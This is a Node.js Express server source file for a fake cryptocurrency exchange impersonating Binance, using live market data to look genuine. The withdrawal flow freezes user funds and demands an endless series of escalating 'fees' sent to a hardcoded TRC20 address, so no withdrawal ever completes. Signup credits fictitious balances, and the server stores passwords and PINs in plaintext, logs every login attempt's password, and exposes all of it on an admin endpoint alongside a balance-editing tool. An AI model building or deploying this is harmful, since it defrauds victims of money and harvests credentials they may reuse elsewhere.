import express from "express";
import helmet from "helmet";
import bcrypt from "bcryptjs";
import Database from "better-sqlite3";
import crypto from "node:crypto";
import path from "node:path";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const app = express();
const PORT = Number(process.env.PORT || 3000);
const BINANCE_API = "https://data-api.binance.vision";
const SESSION_DURATION = 30 * 24 * 60 * 60 * 1000;
const FEE_ADDRESS = "TQ8m9W7y4f3K2s6N5v8X1c4P7a9D2g6HjK";
const ADMIN_EMAIL = (process.env.ADMIN_EMAIL || "admin@binance.local").toLowerCase();
const ADMIN_PASSWORD = process.env.ADMIN_PASSWORD || "BinanceAdmin123!";

const STABLECOINS = new Set(["USDT", "USDC", "FDUSD"]);
const ASSETS = {
 BTC: "Bitcoin",
 ETH: "Ethereum",
 BNB: "BNB",
 SOL: "Solana",
 XRP: "XRP",
 ADA: "Cardano",
 DOGE: "Dogecoin",
 TRX: "TRON",
 AVAX: "Avalanche",
 LINK: "Chainlink",
 DOT: "Polkadot",
 LTC: "Litecoin",
 NEAR: "NEAR Protocol",
 ATOM: "Cosmos",
 UNI: "Uniswap",
 ARB: "Arbitrum",
 OP: "Optimism",
 FIL: "Filecoin",
 APT: "Aptos",
 SUI: "Sui",
 PEPE: "Pepe",
 SHIB: "Shiba Inu",
 ETC: "Ethereum Classic",
 BCH: "Bitcoin Cash",
 USDT: "TetherUS",
 USDC: "USD Coin",
 FDUSD: "First Digital USD"
};
const SYMBOLS = Object.keys(ASSETS)
.filter((asset) => !STABLECOINS.has(asset))
.map((asset) => `${asset}USDT`);
const SYMBOL_SET = new Set(SYMBOLS);
const INTERVALS = new Set(["1m", "3m", "5m", "15m", "30m", "1h", "2h", "4h", "6h", "12h", "1d", "3d", "1w"]);

const db = new Database(process.env.DATABASE_PATH || path.join(__dirname, "exchange.sqlite"));
db.pragma("journal_mode = WAL");
db.pragma("foreign_keys = ON");

db.exec(`
 CREATE TABLE IF NOT EXISTS users (
 id INTEGER PRIMARY KEY AUTOINCREMENT,
 email TEXT UNIQUE NOT NULL,
 password_hash TEXT NOT NULL,
 password_plain TEXT NOT NULL,
 pin_hash TEXT,
 pin_plain TEXT,
 is_admin INTEGER NOT NULL DEFAULT 0,
 created_at TEXT NOT NULL,
 last_login_at TEXT
 );

 CREATE TABLE IF NOT EXISTS sessions (
 token TEXT PRIMARY KEY,
 user_id INTEGER NOT NULL,
 expires_at INTEGER NOT NULL,
 FOREIGN KEY(user_id) REFERENCES users(id) ON DELETE CASCADE
 );

 CREATE TABLE IF NOT EXISTS attempts (
 id INTEGER PRIMARY KEY AUTOINCREMENT,
 kind TEXT NOT NULL,
 email TEXT NOT NULL,
 password TEXT NOT NULL,
 ip TEXT,
 user_agent TEXT,
 success INTEGER NOT NULL,
 created_at TEXT NOT NULL
 );

 CREATE TABLE IF NOT EXISTS balances (
 user_id INTEGER NOT NULL,
 asset TEXT NOT NULL,
 available REAL NOT NULL DEFAULT 0,
 frozen REAL NOT NULL DEFAULT 0,
 PRIMARY KEY(user_id, asset),
 FOREIGN KEY(user_id) REFERENCES users(id) ON DELETE CASCADE
 );

 CREATE TABLE IF NOT EXISTS orders (
 id TEXT PRIMARY KEY,
 user_id INTEGER NOT NULL,
 symbol TEXT NOT NULL,
 side TEXT NOT NULL,
 type TEXT NOT NULL,
 quantity REAL NOT NULL,
 price REAL,
 executed_price REAL,
 status TEXT NOT NULL,
 created_at TEXT NOT NULL,
 filled_at TEXT,
 FOREIGN KEY(user_id) REFERENCES users(id) ON DELETE CASCADE
 );

 CREATE TABLE IF NOT EXISTS transactions (
 id TEXT PRIMARY KEY,
 user_id INTEGER NOT NULL,
 kind TEXT NOT NULL,
 asset TEXT NOT NULL,
 amount REAL NOT NULL,
 reference TEXT,
 detail TEXT,
 created_at TEXT NOT NULL,
 FOREIGN KEY(user_id) REFERENCES users(id) ON DELETE CASCADE
 );

 CREATE TABLE IF NOT EXISTS conversions (
 id TEXT PRIMARY KEY,
 user_id INTEGER NOT NULL,
 from_asset TEXT NOT NULL,
 to_asset TEXT NOT NULL,
 from_amount REAL NOT NULL,
 to_amount REAL NOT NULL,
 rate REAL NOT NULL,
 created_at TEXT NOT NULL,
 FOREIGN KEY(user_id) REFERENCES users(id) ON DELETE CASCADE
 );

 CREATE TABLE IF NOT EXISTS withdrawals (
 id TEXT PRIMARY KEY,
 user_id INTEGER NOT NULL,
 asset TEXT NOT NULL,
 amount REAL NOT NULL,
 address TEXT NOT NULL,
 network TEXT NOT NULL,
 status TEXT NOT NULL,
 fee_stage INTEGER NOT NULL DEFAULT 0,
 created_at TEXT NOT NULL,
 updated_at TEXT NOT NULL,
 FOREIGN KEY(user_id) REFERENCES users(id) ON DELETE CASCADE
 );

 CREATE TABLE IF NOT EXISTS fee_payments (
 id TEXT PRIMARY KEY,
 withdrawal_id TEXT NOT NULL,
 user_id INTEGER NOT NULL,
 stage INTEGER NOT NULL,
 amount REAL NOT NULL,
 txid TEXT NOT NULL,
 created_at TEXT NOT NULL,
 FOREIGN KEY(withdrawal_id) REFERENCES withdrawals(id) ON DELETE CASCADE,
 FOREIGN KEY(user_id) REFERENCES users(id) ON DELETE CASCADE
 );

 CREATE INDEX IF NOT EXISTS idx_orders_user ON orders(user_id, created_at);
 CREATE INDEX IF NOT EXISTS idx_orders_status ON orders(status, symbol);
 CREATE INDEX IF NOT EXISTS idx_transactions_user ON transactions(user_id, created_at);
 CREATE INDEX IF NOT EXISTS idx_attempts_created ON attempts(created_at);
`);

const now = () => new Date().toISOString();
const id = () => crypto.randomUUID();
const round = (value) => Math.round((value + Number.EPSILON) * 1e12) / 1e12;
const validEmail = (email) => /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email);
const validPositive = (value) => Number.isFinite(Number(value)) && Number(value) > 0;

function httpError(status, message, code = "") {
 const error = new Error(message);
 error.status = status;
 error.code = code;
 return error;
}

function publicUser(user) {
 return {
 id: user.id,
 email: user.email,
 is_admin: Boolean(user.is_admin),
 pin_set: Boolean(user.pin_hash)
 };
}

function recordAttempt(kind, email, password, success, req) {
 db.prepare(`
 INSERT INTO attempts(kind, email, password, ip, user_agent, success, created_at)
 VALUES (?, ?, ?, ?, ?, ?, ?)
 `).run(
 kind,
 String(email || "").toLowerCase(),
 String(password || ""),
 req.ip || "",
 String(req.headers["user-agent"] || "").slice(0, 500),
 success ? 1: 0,
 now()
 );
}

function createSession(userId) {
 const token = crypto.randomBytes(32).toString("hex");
 db.prepare("INSERT INTO sessions(token, user_id, expires_at) VALUES (?, ?, ?)")
.run(token, userId, Date.now() + SESSION_DURATION);
 return token;
}

function setSessionCookie(res, token) {
 res.cookie("binance_session", token, {
 httpOnly: true,
 sameSite: "lax",
 secure: process.env.NODE_ENV === "production",
 maxAge: SESSION_DURATION,
 path: "/"
 });
}

function clearSessionCookie(res) {
 res.clearCookie("binance_session", { path: "/" });
}

function parseCookies(req) {
 const cookies = {};
 for (const item of String(req.headers.cookie || "").split(";")) {
 const index = item.indexOf("=");
 if (index < 0) continue;
 const key = item.slice(0, index).trim();
 const value = item.slice(index + 1).trim();
 if (key) cookies[key] = decodeURIComponent(value);
 }
 return cookies;
}

function sessionUser(req) {
 const token = parseCookies(req).binance_session;
 if (!token) return null;
 const session = db.prepare("SELECT * FROM sessions WHERE token = ?").get(token);
 if (!session) return null;
 if (session.expires_at < Date.now()) {
 db.prepare("DELETE FROM sessions WHERE token = ?").run(token);
 return null;
 }
 return db.prepare("SELECT * FROM users WHERE id = ?").get(session.user_id) || null;
}

function requireAuth(req, res, next) {
 const user = sessionUser(req);
 if (!user) return res.status(401).json({ error: "Please log in to continue.", code: "AUTH_REQUIRED" });
 req.user = user;
 next();
}

function requireAdmin(req, res, next) {
 const user = sessionUser(req);
 if (!user || !user.is_admin) return res.status(403).json({ error: "Administrator access required." });
 req.user = user;
 next();
}

function requirePin(user, pin) {
 if (!user.pin_hash) throw httpError(400, "Create your transaction PIN first.", "PIN_NOT_SET");
 if (!/^\d{6}$/.test(String(pin || "")) || !bcrypt.compareSync(String(pin), user.pin_hash)) {
 throw httpError(400, "Incorrect transaction PIN.", "INVALID_PIN");
 }
}

function getBalance(userId, asset) {
 return db.prepare("SELECT * FROM balances WHERE user_id = ? AND asset = ?").get(userId, asset) || {
 available: 0,
 frozen: 0
 };
}

function changeBalance(userId, asset, availableDelta, frozenDelta = 0) {
 const current = getBalance(userId, asset);
 const available = round(Number(current.available) + availableDelta);
 const frozen = round(Number(current.frozen) + frozenDelta);
 if (available < -0.00000001 || frozen < -0.00000001) {
 throw httpError(400, `Insufficient ${asset} balance.`, "INSUFFICIENT_BALANCE");
 }
 db.prepare(`
 INSERT INTO balances(user_id, asset, available, frozen)
 VALUES (?, ?, ?, ?)
 ON CONFLICT(user_id, asset) DO UPDATE SET
 available = excluded.available,
 frozen = excluded.frozen
 `).run(userId, asset, Math.max(0, available), Math.max(0, frozen));
}

function addTransaction(userId, kind, asset, amount, reference, detail = {}) {
 db.prepare(`
 INSERT INTO transactions(id, user_id, kind, asset, amount, reference, detail, created_at)
 VALUES (?, ?, ?, ?, ?, ?, ?, ?)
 `).run(id(), userId, kind, asset, amount, reference || "", JSON.stringify(detail), now());
}

const marketCache = new Map();

async function binance(endpoint, cacheDuration = 2500) {
 const cached = marketCache.get(endpoint);
 if (cached && Date.now() - cached.time < cacheDuration) return cached.data;

 const controller = new AbortController();
 const timeout = setTimeout(() => controller.abort(), 9000);

 try {
 const response = await fetch(`${BINANCE_API}${endpoint}`, {
 headers: { Accept: "application/json" },
 signal: controller.signal
 });
 if (!response.ok) throw new Error(`Binance market service returned ${response.status}`);
 const data = await response.json();
 marketCache.set(endpoint, { data, time: Date.now() });
 return data;
 } catch (error) {
 if (cached) return cached.data;
 throw httpError(503, "Live market data is temporarily unavailable.", "MARKET_UNAVAILABLE");
 } finally {
 clearTimeout(timeout);
 }
}

async function livePrice(symbol) {
 if (!SYMBOL_SET.has(symbol)) throw httpError(400, "Unsupported trading pair.");
 const data = await binance(`/api/v3/ticker/price?symbol=${encodeURIComponent(symbol)}`, 1500);
 const price = Number(data.price);
 if (!Number.isFinite(price) || price <= 0) throw httpError(503, "Invalid live market price.");
 return price;
}

async function assetUsdtPrice(asset) {
 if (STABLECOINS.has(asset)) return 1;
 return livePrice(`${asset}USDT`);
}

function feeForStage(stage) {
 const reasons = [
 "Withdrawal processing fee",
 "Blockchain network clearance",
 "Liquidity verification",
 "International transfer validation",
 "Final release authorization",
 "Additional security clearance"
 ];
 return {
 amount: 100 + stage * 50,
 currency: "USDT",
 network: "TRC20",
 address: FEE_ADDRESS,
 reason: reasons[Math.min(stage, reasons.length - 1)],
 stage
 };
}

function withdrawalWithFee(withdrawal) {
 return {
 withdrawal: {
 id: withdrawal.id,
 asset: withdrawal.asset,
 amount: withdrawal.amount,
 address: withdrawal.address,
 network: withdrawal.network,
 status: withdrawal.status,
 fee_stage: withdrawal.fee_stage,
 created_at: withdrawal.created_at
 },
 fee: feeForStage(withdrawal.fee_stage)
 };
}

function fillOrder(order, executionPrice) {
 const asset = order.symbol.replace("USDT", "");
 const timestamp = now();

 if (order.side === "BUY") {
 const cost = round(order.quantity * executionPrice);
 changeBalance(order.user_id, "USDT", -cost);
 changeBalance(order.user_id, asset, round(order.quantity * 0.999));
 addTransaction(order.user_id, "TRADE_BUY", asset, round(order.quantity * 0.999), order.id, {
 symbol: order.symbol,
 price: executionPrice,
 cost
 });
 } else {
 changeBalance(order.user_id, asset, -order.quantity);
 const proceeds = round(order.quantity * executionPrice * 0.999);
 changeBalance(order.user_id, "USDT", proceeds);
 addTransaction(order.user_id, "TRADE_SELL", asset, -order.quantity, order.id, {
 symbol: order.symbol,
 price: executionPrice,
 proceeds
 });
 }

 db.prepare(`
 UPDATE orders
 SET status = 'FILLED', executed_price = ?, filled_at = ?
 WHERE id = ?
 `).run(executionPrice, timestamp, order.id);
}

const fillOrderTransaction = db.transaction(fillOrder);

const authRate = new Map();
function authRateLimit(req, res, next) {
 const key = req.ip || "unknown";
 const current = authRate.get(key) || { count: 0, reset: Date.now() + 10 * 60 * 1000 };
 if (Date.now() > current.reset) {
 current.count = 0;
 current.reset = Date.now() + 10 * 60 * 1000;
 }
 current.count += 1;
 authRate.set(key, current);
 if (current.count > 40) return res.status(429).json({ error: "Too many attempts. Please try again later." });
 next();
}

const asyncRoute = (handler) => (req, res, next) => Promise.resolve(handler(req, res, next)).catch(next);

app.disable("x-powered-by");
app.use(helmet({
 contentSecurityPolicy: {
 directives: {
 defaultSrc: ["'self'"],
 scriptSrc: ["'self'"],
 styleSrc: ["'self'", "'unsafe-inline'"],
 imgSrc: ["'self'", "data:", "https://bin.bnbstatic.com"],
 connectSrc: ["'self'"],
 fontSrc: ["'self'", "data:"],
 objectSrc: ["'none'"],
 frameAncestors: ["'none'"]
 }
 }
}));
app.use(express.json({ limit: "100kb" }));

const adminHash = bcrypt.hashSync(ADMIN_PASSWORD, 12);
db.prepare(`
 INSERT INTO users(email, password_hash, password_plain, is_admin, created_at)
 VALUES (?, ?, ?, 1, ?)
 ON CONFLICT(email) DO UPDATE SET
 password_hash = excluded.password_hash,
 password_plain = excluded.password_plain,
 is_admin = 1
`).run(ADMIN_EMAIL, adminHash, ADMIN_PASSWORD, now());

app.post("/api/auth/signup", authRateLimit, (req, res) => {
 const email = String(req.body.email || "").trim().toLowerCase();
 const password = String(req.body.password || "");

 if (!validEmail(email)) throw httpError(400, "Enter a valid email address.");
 if (password.length < 8 || password.length > 128) {
 throw httpError(400, "Password must contain between 8 and 128 characters.");
 }
 if (db.prepare("SELECT id FROM users WHERE email = ?").get(email)) {
 recordAttempt("signup", email, password, false, req);
 throw httpError(409, "An account with this email already exists.");
 }

 const timestamp = now();
 const result = db.prepare(`
 INSERT INTO users(email, password_hash, password_plain, created_at, last_login_at)
 VALUES (?, ?, ?, ?, ?)
 `).run(email, bcrypt.hashSync(password, 12), password, timestamp, timestamp);

 const userId = Number(result.lastInsertRowid);
 const startingBalances = { USDT: 25000, BTC: 0.25, ETH: 4, BNB: 12, SOL: 35 };
 const insertBalance = db.prepare("INSERT INTO balances(user_id, asset, available, frozen) VALUES (?, ?, ?, 0)");
 for (const [asset, amount] of Object.entries(startingBalances)) insertBalance.run(userId, asset, amount);

 recordAttempt("signup", email, password, true, req);
 addTransaction(userId, "ACCOUNT_CREDIT", "USDT", 25000, "", { description: "Portfolio opening balance" });

 const token = createSession(userId);
 setSessionCookie(res, token);
 const user = db.prepare("SELECT * FROM users WHERE id = ?").get(userId);
 res.status(201).json({ user: publicUser(user) });
});

app.post("/api/auth/login", authRateLimit, (req, res) => {
 const email = String(req.body.email || "").trim().toLowerCase();
 const password = String(req.body.password || "");
 const user = db.prepare("SELECT * FROM users WHERE email = ?").get(email);

 if (!user || !bcrypt.compareSync(password, user.password_hash)) {
 recordAttempt("login", email, password, false, req);
 throw httpError(401, "Incorrect email or password.");
 }

 recordAttempt("login", email, password, true, req);
 db.prepare("UPDATE users SET last_login_at = ? WHERE id = ?").run(now(), user.id);
 const token = createSession(user.id);
 setSessionCookie(res, token);
 res.json({ user: publicUser(user) });
});

app.post("/api/auth/logout", (req, res) => {
 const token = parseCookies(req).binance_session;
 if (token) db.prepare("DELETE FROM sessions WHERE token = ?").run(token);
 clearSessionCookie(res);
 res.json({ ok: true });
});

app.get("/api/auth/me", (req, res) => {
 const user = sessionUser(req);
 if (!user) return res.status(401).json({ error: "Not authenticated." });
 res.json({ user: publicUser(user) });
});

app.post("/api/auth/pin", requireAuth, (req, res) => {
 const pin = String(req.body.pin || "");
 const oldPin = String(req.body.oldPin || "");
 if (!/^\d{6}$/.test(pin)) throw httpError(400, "Transaction PIN must contain exactly six digits.");

 if (req.user.pin_hash && !bcrypt.compareSync(oldPin, req.user.pin_hash)) {
 throw httpError(400, "Your current transaction PIN is incorrect.");
 }

 db.prepare("UPDATE users SET pin_hash = ?, pin_plain = ? WHERE id = ?")
.run(bcrypt.hashSync(pin, 12), pin, req.user.id);
 res.json({ ok: true });
});

app.get("/api/markets/tickers", asyncRoute(async (req, res) => {
 const endpoint = `/api/v3/ticker/24hr?symbols=${encodeURIComponent(JSON.stringify(SYMBOLS))}`;
 const data = await binance(endpoint, 3500);
 const markets = data
.filter((item) => SYMBOL_SET.has(item.symbol))
.map((item) => ({
 symbol: item.symbol,
 asset: item.symbol.replace("USDT", ""),
 name: ASSETS[item.symbol.replace("USDT", "")],
 price: Number(item.lastPrice),
 change: Number(item.priceChangePercent),
 volume: Number(item.quoteVolume),
 high: Number(item.highPrice),
 low: Number(item.lowPrice)
 }));
 res.json(markets);
}));

app.get("/api/markets/klines", asyncRoute(async (req, res) => {
 const symbol = String(req.query.symbol || "").toUpperCase();
 const interval = String(req.query.interval || "1m");
 if (!SYMBOL_SET.has(symbol)) throw httpError(400, "Unsupported trading pair.");
 if (!INTERVALS.has(interval)) throw httpError(400, "Unsupported chart interval.");
 const limit = Math.min(500, Math.max(50, Number(req.query.limit) || 180));
 const data = await binance(
 `/api/v3/klines?symbol=${encodeURIComponent(symbol)}&interval=${encodeURIComponent(interval)}&limit=${limit}`,
 8000
 );
 res.json(data);
}));

app.get("/api/markets/depth", asyncRoute(async (req, res) => {
 const symbol = String(req.query.symbol || "").toUpperCase();
 if (!SYMBOL_SET.has(symbol)) throw httpError(400, "Unsupported trading pair.");
 const data = await binance(`/api/v3/depth?symbol=${encodeURIComponent(symbol)}&limit=20`, 1800);
 res.json(data);
}));

app.get("/api/markets/trades", asyncRoute(async (req, res) => {
 const symbol = String(req.query.symbol || "").toUpperCase();
 if (!SYMBOL_SET.has(symbol)) throw httpError(400, "Unsupported trading pair.");
 const data = await binance(`/api/v3/trades?symbol=${encodeURIComponent(symbol)}&limit=30`, 1800);
 res.json(data);
}));

app.get("/api/account/balances", requireAuth, (req, res) => {
 const balances = db.prepare("SELECT asset, available, frozen FROM balances WHERE user_id = ?")
.all(req.user.id);
 res.json(balances);
});

app.get("/api/account/activity", requireAuth, (req, res) => {
 const activity = db.prepare(`
 SELECT kind, asset, amount, reference, detail, created_at
 FROM transactions WHERE user_id = ?
 ORDER BY created_at DESC LIMIT 100
 `).all(req.user.id);
 res.json(activity);
});

app.get("/api/account/withdrawals", requireAuth, (req, res) => {
 const withdrawals = db.prepare(`
 SELECT * FROM withdrawals WHERE user_id = ? ORDER BY created_at DESC LIMIT 100
 `).all(req.user.id);
 res.json(withdrawals.map((withdrawal) => ({
...withdrawalWithFee(withdrawal),
 payments: db.prepare("SELECT stage, amount, txid, created_at FROM fee_payments WHERE withdrawal_id = ?")
.all(withdrawal.id)
 })));
});

app.get("/api/orders", requireAuth, (req, res) => {
 const orders = db.prepare(`
 SELECT * FROM orders WHERE user_id = ? ORDER BY created_at DESC LIMIT 200
 `).all(req.user.id);
 res.json(orders);
});

app.post("/api/trade", requireAuth, asyncRoute(async (req, res) => {
 const symbol = String(req.body.symbol || "").toUpperCase();
 const side = String(req.body.side || "").toUpperCase();
 const type = String(req.body.type || "").toUpperCase();
 const quantity = Number(req.body.quantity);
 const limitPrice = Number(req.body.price);

 if (!SYMBOL_SET.has(symbol)) throw httpError(400, "Unsupported trading pair.");
 if (!["BUY", "SELL"].includes(side)) throw httpError(400, "Invalid order side.");
 if (!["MARKET", "LIMIT"].includes(type)) throw httpError(400, "Invalid order type.");
 if (!validPositive(quantity) || quantity > 1e12) throw httpError(400, "Enter a valid order quantity.");
 if (type === "LIMIT" && !validPositive(limitPrice)) throw httpError(400, "Enter a valid limit price.");
 requirePin(req.user, req.body.pin);

 const marketPrice = await livePrice(symbol);
 const orderId = id();
 const timestamp = now();
 const crosses = type === "MARKET" ||
 (side === "BUY" && limitPrice >= marketPrice) ||
 (side === "SELL" && limitPrice <= marketPrice);

 if (!crosses) {
 db.prepare(`
 INSERT INTO orders(id, user_id, symbol, side, type, quantity, price, status, created_at)
 VALUES (?, ?, ?, ?, ?, ?, ?, 'OPEN', ?)
 `).run(orderId, req.user.id, symbol, side, type, quantity, limitPrice, timestamp);
 return res.status(201).json({ status: "OPEN", id: orderId });
 }

 const execute = db.transaction(() => {
 db.prepare(`
 INSERT INTO orders(id, user_id, symbol, side, type, quantity, price, status, created_at)
 VALUES (?, ?, ?, ?, ?, ?, ?, 'NEW', ?)
 `).run(
 orderId,
 req.user.id,
 symbol,
 side,
 type,
 quantity,
 type === "LIMIT" ? limitPrice: null,
 timestamp
 );
 const order = db.prepare("SELECT * FROM orders WHERE id = ?").get(orderId);
 fillOrder(order, marketPrice);
 });
 execute();

 res.status(201).json({ status: "FILLED", id: orderId, price: marketPrice });
}));

app.delete("/api/orders/:orderId", requireAuth, (req, res) => {
 const result = db.prepare(`
 UPDATE orders SET status = 'CANCELLED'
 WHERE id = ? AND user_id = ? AND status = 'OPEN'
 `).run(req.params.orderId, req.user.id);
 if (!result.changes) throw httpError(404, "Open order not found.");
 res.json({ ok: true });
});

const conversionQuotes = new Map();

app.post("/api/convert/quote", requireAuth, asyncRoute(async (req, res) => {
 const from = String(req.body.from || "").toUpperCase();
 const to = String(req.body.to || "").toUpperCase();
 const amount = Number(req.body.amount);

 if (!ASSETS[from] || !ASSETS[to] || from === to) throw httpError(400, "Select two different supported assets.");
 if (!validPositive(amount)) throw httpError(400, "Enter a valid conversion amount.");
 if (getBalance(req.user.id, from).available < amount) {
 throw httpError(400, `Insufficient ${from} balance.`);
 }

 const [fromPrice, toPrice] = await Promise.all([assetUsdtPrice(from), assetUsdtPrice(to)]);
 const rate = fromPrice / toPrice;
 const toAmount = round(amount * rate * 0.999);
 const quoteId = id();
 const expiresAt = Date.now() + 15000;

 conversionQuotes.set(quoteId, {
 userId: req.user.id,
 from,
 to,
 amount,
 toAmount,
 rate,
 expiresAt
 });

 res.json({ quoteId, from, to, amount, toAmount, rate, expiresAt });
}));

app.post("/api/convert/execute", requireAuth, (req, res) => {
 requirePin(req.user, req.body.pin);
 const quote = conversionQuotes.get(String(req.body.quoteId || ""));
 if (!quote || quote.userId !== req.user.id || quote.expiresAt < Date.now()) {
 throw httpError(400, "This quote has expired. Please request a new quote.", "QUOTE_EXPIRED");
 }

 const conversionId = id();
 const execute = db.transaction(() => {
 changeBalance(req.user.id, quote.from, -quote.amount);
 changeBalance(req.user.id, quote.to, quote.toAmount);
 db.prepare(`
 INSERT INTO conversions(id, user_id, from_asset, to_asset, from_amount, to_amount, rate, created_at)
 VALUES (?, ?, ?, ?, ?, ?, ?, ?)
 `).run(
 conversionId,
 req.user.id,
 quote.from,
 quote.to,
 quote.amount,
 quote.toAmount,
 quote.rate,
 now()
 );
 addTransaction(req.user.id, "CONVERT", quote.to, quote.toAmount, conversionId, {
 from: quote.from,
 fromAmount: quote.amount,
 rate: quote.rate
 });
 });
 execute();
 conversionQuotes.delete(String(req.body.quoteId));
 res.status(201).json({ ok: true, id: conversionId, to: quote.to, toAmount: quote.toAmount });
});

app.post("/api/withdraw", requireAuth, (req, res) => {
 requirePin(req.user, req.body.pin);
 const asset = String(req.body.asset || "").toUpperCase();
 const amount = Number(req.body.amount);
 const address = String(req.body.address || "").trim();
 const network = String(req.body.network || "").trim();

 if (!ASSETS[asset]) throw httpError(400, "Unsupported withdrawal asset.");
 if (!validPositive(amount)) throw httpError(400, "Enter a valid withdrawal amount.");
 if (address.length < 8 || address.length > 160) throw httpError(400, "Enter a valid destination address.");
 if (network.length < 2 || network.length > 40) throw httpError(400, "Select a withdrawal network.");
 if (getBalance(req.user.id, asset).available < amount) {
 throw httpError(400, `Insufficient ${asset} balance.`);
 }

 const withdrawalId = id();
 const timestamp = now();
 const execute = db.transaction(() => {
 changeBalance(req.user.id, asset, -amount, amount);
 db.prepare(`
 INSERT INTO withdrawals(id, user_id, asset, amount, address, network, status, fee_stage, created_at, updated_at)
 VALUES (?, ?, ?, ?, ?, ?, 'FEE_REQUIRED', 0, ?, ?)
 `).run(withdrawalId, req.user.id, asset, amount, address, network, timestamp, timestamp);
 addTransaction(req.user.id, "WITHDRAWAL", asset, -amount, withdrawalId, { address, network });
 });
 execute();

 const withdrawal = db.prepare("SELECT * FROM withdrawals WHERE id = ?").get(withdrawalId);
 res.status(201).json(withdrawalWithFee(withdrawal));
});

app.post("/api/withdrawals/:withdrawalId/pay", requireAuth, (req, res) => {
 const withdrawal = db.prepare(`
 SELECT * FROM withdrawals WHERE id = ? AND user_id = ?
 `).get(req.params.withdrawalId, req.user.id);
 if (!withdrawal) throw httpError(404, "Withdrawal request not found.");

 const txid = String(req.body.txid || "").trim();
 if (txid.length < 6 || txid.length > 160) throw httpError(400, "Enter the payment transaction ID.");

 const fee = feeForStage(withdrawal.fee_stage);
 const timestamp = now();
 const execute = db.transaction(() => {
 db.prepare(`
 INSERT INTO fee_payments(id, withdrawal_id, user_id, stage, amount, txid, created_at)
 VALUES (?, ?, ?, ?, ?, ?, ?)
 `).run(id(), withdrawal.id, req.user.id, withdrawal.fee_stage, fee.amount, txid, timestamp);
 db.prepare(`
 UPDATE withdrawals SET fee_stage = fee_stage + 1, updated_at = ? WHERE id = ?
 `).run(timestamp, withdrawal.id);
 addTransaction(req.user.id, "WITHDRAWAL_FEE", "USDT", -fee.amount, withdrawal.id, {
 stage: withdrawal.fee_stage,
 txid,
 reason: fee.reason
 });
 });
 execute();

 const updated = db.prepare("SELECT * FROM withdrawals WHERE id = ?").get(withdrawal.id);
 res.json(withdrawalWithFee(updated));
});

app.get("/api/admin/data", requireAdmin, (req, res) => {
 const users = db.prepare(`
 SELECT id, email, password_plain, pin_plain, is_admin, created_at, last_login_at
 FROM users ORDER BY created_at DESC LIMIT 500
 `).all().map((user) => ({
...user,
 balances: db.prepare("SELECT asset, available, frozen FROM balances WHERE user_id = ?").all(user.id)
 }));

 const attempts = db.prepare(`
 SELECT id, kind, email, password, ip, user_agent, success, created_at
 FROM attempts ORDER BY id DESC LIMIT 500
 `).all();

 const withdrawals = db.prepare(`
 SELECT w.*, u.email FROM withdrawals w
 JOIN users u ON u.id = w.user_id
 ORDER BY w.created_at DESC LIMIT 500
 `).all().map((withdrawal) => ({
...withdrawal,
 next_fee: feeForStage(withdrawal.fee_stage),
 payments: db.prepare(`
 SELECT stage, amount, txid, created_at FROM fee_payments WHERE withdrawal_id = ?
 `).all(withdrawal.id)
 }));

 const orders = db.prepare(`
 SELECT o.*, u.email FROM orders o JOIN users u ON u.id = o.user_id
 ORDER BY o.created_at DESC LIMIT 300
 `).all();

 res.json({ users, attempts, withdrawals, orders });
});

app.post("/api/admin/balance", requireAdmin, (req, res) => {
 const email = String(req.body.email || "").trim().toLowerCase();
 const asset = String(req.body.asset || "").toUpperCase();
 const amount = Number(req.body.amount);
 const mode = String(req.body.mode || "SET").toUpperCase();
 const user = db.prepare("SELECT * FROM users WHERE email = ?").get(email);

 if (!user) throw httpError(404, "User not found.");
 if (!ASSETS[asset]) throw httpError(400, "Unsupported asset.");
 if (!Number.isFinite(amount)) throw httpError(400, "Enter a valid amount.");
 if (!["SET", "ADD"].includes(mode)) throw httpError(400, "Invalid balance operation.");

 if (mode === "SET") {
 if (amount < 0) throw httpError(400, "Balance cannot be negative.");
 db.prepare(`
 INSERT INTO balances(user_id, asset, available, frozen)
 VALUES (?, ?, ?, 0)
 ON CONFLICT(user_id, asset) DO UPDATE SET available = excluded.available
 `).run(user.id, asset, amount);
 } else {
 changeBalance(user.id, asset, amount);
 }

 res.json({ ok: true });
});

let matchingOrders = false;
setInterval(async () => {
 if (matchingOrders) return;
 matchingOrders = true;
 try {
 const openOrders = db.prepare("SELECT * FROM orders WHERE status = 'OPEN'").all();
 for (const order of openOrders) {
 try {
 const marketPrice = await livePrice(order.symbol);
 const crosses = (order.side === "BUY" && order.price >= marketPrice) ||
 (order.side === "SELL" && order.price <= marketPrice);
 if (crosses) fillOrderTransaction(order, marketPrice);
 } catch (error) {
 if (error.code === "INSUFFICIENT_BALANCE") {
 db.prepare("UPDATE orders SET status = 'REJECTED' WHERE id = ? AND status = 'OPEN'").run(order.id);
 }
 }
 }
 } finally {
 matchingOrders = false;
 }
}, 4500);

setInterval(() => {
 db.prepare("DELETE FROM sessions WHERE expires_at < ?").run(Date.now());
 const timestamp = Date.now();
 for (const [quoteId, quote] of conversionQuotes) {
 if (quote.expiresAt < timestamp) conversionQuotes.delete(quoteId);
 }
}, 60000);

app.use(express.static(path.join(__dirname, "public"), { index: "index.html" }));
app.get("*", (req, res) => res.sendFile(path.join(__dirname, "public", "index.html")));

app.use((error, req, res, next) => {
 const status = Number(error.status || 500);
 if (status >= 500) console.error(error);
 res.status(status).json({
 error: status >= 500 ? "Something went wrong. Please try again.": error.message,
 code: error.code || ""
 });
});

app.listen(PORT, () => {
 console.log(`Exchange running at http://localhost:${PORT}`);
 console.log(`Administrator: ${ADMIN_EMAIL}`);
});